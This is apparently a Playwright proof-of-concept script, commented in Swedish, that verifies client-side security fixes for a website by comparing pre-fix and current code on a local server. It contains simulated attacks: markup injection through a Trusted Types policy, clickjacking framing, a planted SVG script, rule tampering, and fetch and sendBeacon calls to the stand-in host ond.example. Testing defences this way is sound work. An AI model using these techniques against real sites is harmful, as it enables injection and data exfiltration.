// PoC för klientfynden. Varje prov körs två gånger i headless Chromium:
// mot koden före åtgärd (filer ur git) och mot nuvarande kod.
//
//   PLAYWRIGHT_CORE=/sökväg/playwright-core/index.mjs node docs/poc/klient.mjs
//
// Kräver en lokal Apache med TLS som svarar för portalcs.se på 127.0.0.1:443
// med förrådet som DocumentRoot. Webbläsaren startas med en regel som pekar
// ALLA värdnamn till 127.0.0.1. Externa värdar (ond.example, www.imy.se)
// besvaras av Playwright-route.
//
// VIKTIGT: Playwrights route.fetch() och APIRequestContext hämtar från
// Node-sidan och följer INTE webbläsarens --host-resolver-rules. De skulle
// alltså nå den riktiga webbplatsen. Skriptet använder dem inte; allt som
// hämtas från Node-sidan går genom lokal() nedan, som bara ansluter till
// 127.0.0.1.
import { execFileSync } from 'node:child_process';
import https from 'node:https';
const { chromium } = await import(process.env.PLAYWRIGHT_CORE || 'playwright-core');

const ROT = new URL('../..', import.meta.url).pathname;
const B = 'https://portalcs.se/';
const git = (ref, fil) => execFileSync('git', ['-C', ROT, 'show', `${ref}:${fil}`]).toString();
const FORE = '814de48', FORE_SAMMANSLAGNING = '29c7be1', FORE_KOD = 'b48f397';

/* Hämtar en adress på portalcs.se från den lokala servern, aldrig från nätet. */
function lokal(url, metod = 'GET') {
  return new Promise((klar, fel) => {
    const u = new URL(url);
    if (u.hostname !== 'portalcs.se') return fel(new Error('lokal() hämtar bara portalcs.se: ' + url));
    const r = https.request({
      host: '127.0.0.1', port: 443, path: u.pathname + u.search, method: metod,
      servername: 'portalcs.se', rejectUnauthorized: false,
      headers: { host: 'portalcs.se', 'accept-encoding': 'identity' },
    }, svar => {
      const delar = [];
      svar.on('data', d => delar.push(d));
      svar.on('end', () => {
        const headers = {};
        for (const [k, v] of Object.entries(svar.headers)) headers[k] = Array.isArray(v) ? v.join(', ') : String(v);
        klar({ status: svar.statusCode, headers, body: Buffer.concat(delar) });
      });
    });
    r.on('error', fel);
    r.end();
  });
}

const browser = await chromium.launch({
  args: ['--host-resolver-rules=MAP * 127.0.0.1', '--ignore-certificate-errors'],
});

/* Öppnar en sida med valfria ändringar:
     filer:  { '/js/main.js': innehåll }  ersätter filer i svaret
     html:   s => s                       ändrar sidans HTML
     header: h => h                       ändrar sidans svarsheadrar
     init:   funktion                     körs i sidan före alla skript   */
async function oppna(url, { filer = {}, html, header, init } = {}) {
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const logg = { undantag: [], konsol: [] };
  page.on('pageerror', e => logg.undantag.push(e.message.split('\n')[0]));
  page.on('console', m => {
    if (m.type() === 'error' && !m.text().includes('Permissions-Policy')) logg.konsol.push(m.text().split('\n')[0]);
  });
  if (init) await page.addInitScript(init);
  await page.route(B + '**', async route => {
    const sokvag = new URL(route.request().url()).pathname;
    if (Object.prototype.hasOwnProperty.call(filer, sokvag)) {
      return route.fulfill({ status: 200, contentType: 'text/javascript; charset=utf-8', body: filer[sokvag] });
    }
    if (!html && !header) return route.continue();   // webbläsarens nät, pekat till 127.0.0.1
    const svar = await lokal(route.request().url(), route.request().method());
    const ar_sida = (svar.headers['content-type'] || '').startsWith('text/html');
    if (!ar_sida) return route.fulfill({ status: svar.status, headers: svar.headers, body: svar.body });
    const h = header ? header({ ...svar.headers }) : svar.headers;
    const kropp = html ? html(svar.body.toString('utf8')) : svar.body;
    delete h['content-length'];
    return route.fulfill({ status: svar.status, headers: h, body: kropp });
  });
  await page.goto(url, { waitUntil: 'load' });
  return { ctx, page, logg };
}

async function skriv(page) {
  await page.evaluate(() => { const f = document.getElementById('k-namn'); f.value = 'Prov'; f.dispatchEvent(new Event('input')); });
}

const resultat = [];
function rad(id, variant, prov, utfall) {
  resultat.push({ id, variant, prov, utfall });
  console.log(`${id.padEnd(4)} ${variant.padEnd(8)} ${prov.padEnd(58)} ${utfall}`);
}

// Gör om CSP och referrer i svaret till läget före åtgärd.
const gammalCsp = s => s.replace("default-src 'none'", "default-src 'self'")
  .replace("base-uri 'none'", "base-uri 'self'").replace("trusted-types 'none'", 'trusted-types portal-html');
const gamlaHeadrar = h => {
  h['content-security-policy'] = gammalCsp(h['content-security-policy']);
  h['referrer-policy'] = 'strict-origin-when-cross-origin';
  return h;
};
// Årtalet står redan som 2026 i HTML. Det nollas, så att provet visar om skriptet hann sätta det.
const nollaAr = s => s.replace(/(<span data-year>)\d{4}/g, '$10000');
const gammalHtml = s => gammalCsp(s).replace('content="no-referrer"', 'content="strict-origin-when-cross-origin"');

/* ---------- K01 Trusted Types: oanvänt policynamn ---------- */
for (const [variant, opt] of [['före', { header: gamlaHeadrar, html: gammalHtml }], ['efter', {}]]) {
  const { ctx, page } = await oppna(B, opt);
  const u = await page.evaluate(() => {
    try {
      const p = trustedTypes.createPolicy('portal-html', { createHTML: s => s });
      const d = document.createElement('div');
      d.innerHTML = p.createHTML('<b id="injicerad">markup</b>');
      document.body.append(d);
      return 'policy skapad, markup skriven till DOM: ' + !!document.getElementById('injicerad');
    } catch (e) { return 'stoppat: ' + e.name; }
  });
  rad('K01', variant, "trustedTypes.createPolicy('portal-html') + innerHTML", u);
  await ctx.close();
}

/* ---------- K02 Ramskydd i JavaScript (när headern frame-ancestors saknas) ----------
   Headern från servern tas bort i provet, så att bara skriptets eget skydd prövas. */
const utanRamheadrar = h => { delete h['x-frame-options']; h['content-security-policy'] = h['content-security-policy'].replace(" frame-ancestors 'none';", ''); return h; };
for (const [variant, mainjs] of [['före', git(FORE, 'js/main.js')], ['efter', git('HEAD', 'js/main.js')]]) {
  for (const sandbox of ['', 'allow-scripts allow-same-origin']) {
    const ctx = await browser.newContext(); const page = await ctx.newPage();
    await page.route('https://ond.example/', r => r.fulfill({
      contentType: 'text/html',
      body: `<iframe id="ram" ${sandbox ? `sandbox="${sandbox}"` : ''} src="${B}" width="800" height="600"></iframe>`,
    }));
    await page.route(B + '**', async route => {
      const sokvag = new URL(route.request().url()).pathname;
      if (sokvag === '/js/main.js') return route.fulfill({ contentType: 'text/javascript', body: mainjs });
      const svar = await lokal(route.request().url());
      return route.fulfill({ status: svar.status, headers: utanRamheadrar({ ...svar.headers }), body: svar.body });
    });
    await page.goto('https://ond.example/'); await page.waitForTimeout(1200);
    const toppUrl = page.url();
    const ram = page.frames().find(f => f.url().startsWith(B));
    let syns = 'ingen ram kvar';
    if (ram) syns = await ram.evaluate(() => (document.documentElement.hidden ? 'dold' : 'SYNLIG och klickbar') + ` (${document.body.innerText.length} tecken text)`);
    rad('K02', variant, `inramad ${sandbox ? 'i sandbox utan allow-top-navigation' : 'utan sandbox'}`, `topp: ${toppUrl.startsWith(B) ? 'utbruten' : 'kvar på ond.example'}, ram: ${syns}`);
    await ctx.close();
  }
}

/* ---------- F10 Referrer till externa webbplatser ---------- */
for (const [variant, opt] of [
  ['före', { header: gamlaHeadrar, html: s => gammalHtml(s).replace(/ rel="noopener noreferrer"/g, '') }],
  ['bara rel', { header: gamlaHeadrar, html: gammalHtml }],
  ['efter', {}],
]) {
  const { ctx, page } = await oppna(B + 'artiklar/miljodata-lackan-sa-skyddar-du-dig.html', opt);
  let referer = null;
  await page.route('https://www.imy.se/**', r => {
    referer = r.request().headers()['referer'] || '(ingen)';
    r.fulfill({ contentType: 'text/html', body: '<script>document.title = document.referrer || "(ingen)"</script>' });
  });
  await Promise.all([page.waitForURL(/imy\.se/), page.locator('a[href^="https://www.imy.se/"]').first().click()]);
  await page.waitForTimeout(300);
  rad('F10', variant, 'klick på extern länk: Referer / document.referrer hos imy.se', `${referer} / ${await page.title()}`);
  await ctx.close();
}

/* ---------- K05 Selektor byggd av ett attributvärde (valText) ---------- */
for (const [variant, mainjs] of [['före', git(FORE_SAMMANSLAGNING, 'js/main.js')], ['efter', git('HEAD', 'js/main.js')]]) {
  const { ctx, page, logg } = await oppna(B, {
    filer: { '/js/main.js': mainjs },
    html: s => nollaAr(s).replace('</main>', '<a data-boka="saknas)" href="mailto:info@portalcs.se">x</a></main>'),
  });
  await skriv(page);
  const u = await page.evaluate(() => ({
    ar: document.querySelector('[data-year]').textContent === String(new Date().getFullYear()),
    mejl: document.getElementById('k-skicka').getAttribute('href').includes('Prov'),
    guide: document.querySelectorAll('#nis2-guide select').length,
  }));
  rad('K05', variant, 'data-boka="saknas)" i markup', `undantag: ${logg.undantag[0] || logg.konsol[0] || 'inget'} | guide ${u.guide}/3, mejl ${u.mejl ? 'ok' : 'DÖD'}, årtal ${u.ar ? 'ok' : 'DÖTT'}`);
  await ctx.close();
}

/* ---------- K06–K08 Ett fel i en del stoppar resten ---------- */
const FELFALL = [
  ['K06', 'ritytan ger null (getContext)', { init: () => { HTMLCanvasElement.prototype.getContext = () => null; } }],
  ['K07', 'regelfilen har fel form (sektorer: null)', { filer: { '/js/nis2-regler.js': 'const NIS2_REGLER = { verifierad: true, sektorer: null };' } }],
  ['K07', 'prioriteringsfilen har fel form (exempel: null)', { filer: { '/js/prioriteringar.js': 'const PRIORITERINGAR = { standard: "grund", exempel: null };' } }],
  ['K08', 'första delen kastar ett fel', { init: () => { const q = Document.prototype.querySelectorAll; Document.prototype.querySelectorAll = function (s) { if (s === 'details.panel') throw new Error('injicerat'); return q.call(this, s); }; } }],
];
for (const [id, beskrivning, opt] of FELFALL) {
  for (const [variant, mainjs] of [['före', git(FORE_KOD, 'js/main.js')], ['efter', git('HEAD', 'js/main.js')]]) {
    const { ctx, page, logg } = await oppna(B, { ...opt, html: nollaAr, filer: { ...(opt.filer || {}), '/js/main.js': mainjs } });
    await skriv(page);
    const u = await page.evaluate(() => ({
      ar: document.querySelector('[data-year]').textContent === String(new Date().getFullYear()),
      mejl: document.getElementById('k-skicka').getAttribute('href').includes('Prov'),
      guide: document.querySelectorAll('#nis2-guide select').length,
      skiss: !!document.querySelector('input[name="sortering"]'),
    }));
    const fel = logg.undantag.length ? 'ofångat: ' + logg.undantag[0] : (logg.konsol.length ? 'fångat: ' + logg.konsol[0] : 'inget');
    rad(id, variant, beskrivning, `${fel.slice(0, 70)} | guide ${u.guide}/3, mejl ${u.mejl ? 'ok' : 'DÖD'}, årtal ${u.ar ? 'ok' : 'DÖTT'}`);
    await ctx.close();
  }
}

/* ---------- K09 Regler och lagtext går att ändra efter laddning ---------- */
for (const [variant, ref] of [['före', FORE_KOD], ['efter', 'HEAD']]) {
  const { ctx, page } = await oppna(B, { filer: { '/js/nis2-regler.js': git(ref, 'js/nis2-regler.js'), '/js/situationer.js': git(ref, 'js/situationer.js') } });
  // Simulerar annan kod i sidan (ett tillägg eller en utbytt egen fil) som ändrar svaret.
  await page.evaluate(() => {
    try { NIS2_REGLER.utfall.unshift({ om: {}, status: 'Omfattas inte' }); } catch (e) {}
    try { NIS2_REGLER.förbehåll = 'Ni omfattas inte. Inga åtgärder behövs.'; } catch (e) {}
  });
  await page.locator('details.panel').first().locator('summary').click();
  await page.selectOption('#g-sektor', 'energi'); await page.selectOption('#g-storlek', 'stor'); await page.selectOption('#g-koncern', 'nej');
  const status = await page.locator('.guide-status').textContent();
  const forbehall = await page.locator('.guide-forbehall').textContent();
  rad('K09', variant, 'energi + stor efter ändring av NIS2_REGLER', `"${status}" | förbehåll: "${forbehall.slice(0, 40)}…"`);
  await ctx.close();
}

/* ---------- F15 Låst CSP för filer som öppnas direkt ----------
   En planterad SVG som laddar ett skript från egen domän. Headrarna
   hämtas från den riktiga servern: före = sidornas CSP, efter = låst CSP. */
for (const [variant, kalla] of [['före', 'index.html'], ['efter', 'bilder/logo.svg']]) {
  const ctx = await browser.newContext(); const page = await ctx.newPage();
  const csp = (await lokal(B + kalla)).headers['content-security-policy'];
  await page.route(B + 'bilder/planterad.svg', r => r.fulfill({
    headers: { 'content-type': 'image/svg+xml', 'content-security-policy': csp, 'x-content-type-options': 'nosniff' },
    body: '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script href="/js/planterad.js"/></svg>',
  }));
  await page.route(B + 'js/planterad.js', r => r.fulfill({ contentType: 'text/javascript', body: 'document.documentElement.setAttribute("data-kord", "ja")' }));
  await page.goto(B + 'bilder/planterad.svg'); await page.waitForTimeout(300);
  const kord = await page.evaluate(() => document.documentElement.getAttribute('data-kord') === 'ja');
  rad('F15', variant, 'SVG med <script href="/js/…"> öppnad direkt', kord ? 'skriptet KÖRDES i portalcs.se:s ursprung' : 'skriptet stoppades');
  await ctx.close();
}

/* ---------- Kontroll: CSP stoppar angrepp inifrån sidan (nuvarande kod) ---------- */
{
  const { ctx, page, logg } = await oppna(B);
  const brott = [];
  await page.exposeFunction('__brott', d => brott.push(d));
  const u = await page.evaluate(() => new Promise(klar => {
    document.addEventListener('securitypolicyviolation', e => window.__brott(e.effectiveDirective));
    setTimeout(async () => {
      const r = {}; const prova = async (n, f) => { try { await f(); r[n] = 'TILLÅTET'; } catch (e) { r[n] = 'stoppat (' + e.name + ')'; } };
      await prova('innerHTML', () => { document.body.firstElementChild.innerHTML = '<b>x</b>'; });
      await prova('eval', () => (0, eval)('1'));
      await prova('new Function', () => new Function('return 1')());
      await prova('fetch till egen domän', () => fetch('/robots.txt'));
      await prova('fetch till extern domän', () => fetch('https://ond.example/'));
      await prova('WebSocket', () => new Promise((ok, nej) => { const w = new WebSocket('wss://portalcs.se/'); w.onerror = () => nej(new Error('blockerad')); w.onopen = ok; }));
      const s = document.createElement('div'); s.setAttribute('style', 'position:fixed'); document.body.append(s);
      r['style-attribut'] = getComputedStyle(s).position === 'fixed' ? 'TILLÅTET' : 'stoppat';
      const b = document.createElement('base'); b.href = 'https://ond.example/'; document.head.append(b);
      r['<base> till extern domän'] = document.baseURI.includes('ond.example') ? 'TILLÅTET' : 'stoppat';
      navigator.sendBeacon('https://ond.example/b', 'd');
      setTimeout(() => klar(r), 600);
    }, 0);
  }));
  for (const [k, v] of Object.entries(u)) rad('KTRL', 'efter', k, v);
  rad('KTRL', 'efter', 'sendBeacon till extern domän', brott.includes('connect-src') ? 'stoppat (connect-src)' : 'TILLÅTET');
  await ctx.close();
}

await browser.close();
